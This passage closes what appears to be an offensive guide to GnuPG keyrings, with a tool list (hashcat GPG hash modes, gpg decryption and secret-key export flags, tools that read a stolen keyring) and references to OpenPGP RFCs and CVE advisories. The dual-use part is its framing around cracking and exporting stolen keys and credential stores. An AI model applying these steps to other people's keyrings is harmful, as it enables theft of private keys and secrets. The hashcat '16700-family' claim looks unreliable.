- **hashcat** — `$gpg$` family: mode 17010 (AES-128/AES-256 + SHA-1, the most common form), 17020 (SHA-512), 17030 (SHA-256); 16700-family for symmetric-only OpenPGP. GPU acceleration makes hashcat faster than John for high-volume dictionary attacks on type-3 S2K hashes.
- **GnuPG (gpg/gpg2)** — `--list-packets` (packet-level inspection), `--show-keys` (non-importing key read), `--import`, `--list-secret-keys`, `--batch --yes --pinentry-mode=loopback --passphrase <pw> -d` (non-interactive decryption), `--export-secret-keys --armor` (armored export).
- **passpie / passbolt / pass** — GPG-backed credential stores; their storage layouts are in Phase 6.
- **netpgp** — BSD OpenPGP tooling that reads a stolen GnuPG keyring directly (legacy `secring.gpg` compatibility).
- **pgpdump** — more verbose packet inspection than `gpg --list-packets`; useful for S2K parameter details when gpg's output is ambiguous.

---

## References

- RFC 4880: OpenPGP Message Format (S2K types 0/1/3, secret-key packets 5/7, usage bytes) — https://www.ietf.org/rfc/rfc4880
- RFC 9580: OpenPGP (crypto refresh; Argon2 S2K type 4, v6 keys) — https://www.rfc-editor.org/rfc/rfc9580
- NVD, CVE-2026-24881 (GnuPG KEM stack overflow) — https://nvd.nist.gov/vuln/detail/CVE-2026-24881
- GnuPG T8044 (gpg-agent PKDECRYPT overflow) — https://dev.gnupg.org/T8044
- oss-security, GnuPG 2.5.17 release (T8044/T8045) — https://openwall.com/lists/oss-security/2026/01/27/8
- NVD, CVE-2026-41989 (libgcrypt ECDH heap overflow) — https://nvd.nist.gov/vuln/detail/CVE-2026-41989
- Debian tracker, CVE-2026-41989 — https://security-tracker.debian.org/tracker/CVE-2026-41989
- USN-8319-1: Libgcrypt vulnerabilities (CVE-2026-41989, CVE-2026-41990) — https://ubuntu.com/security/notices/USN-8319-1
- NVD, CVE-2022-34903 (GnuPG signature status-line injection) — https://nvd.nist.gov/vuln/detail/CVE-2022-34903
- oss-security, CVE-2022-34903 disclosure — https://www.openwall.com/lists/oss-security/2022/06/30/1
- GnuPG mailing list: S2K calibration and --s2k-calibration option — https://lists.gnupg.org/pipermail/gnupg-users/2022-August/066217.html
- NVD, CVE-2024-33669 (passbolt extension HIBP leak) — https://nvd.nist.gov/vuln/detail/CVE-2024-33669
- Passbolt security bulletin, CVE-2025-27913 (host header injection) — https://www.passbolt.com/incidents/host-header-injection
- Openwall, John the Ripper gpg2john / gpg format — https://openwall.com/lists/john-dev/2012/08/12/15
- Hashcat forum, GPG hash modes (17010/17020/17030) — https://hashcat.net/forum/printthread.php?tid=12438
- IANA, OpenPGP S2K types registry (Argon2 = type 4) — https://www.iana.org/assignments/openpgp
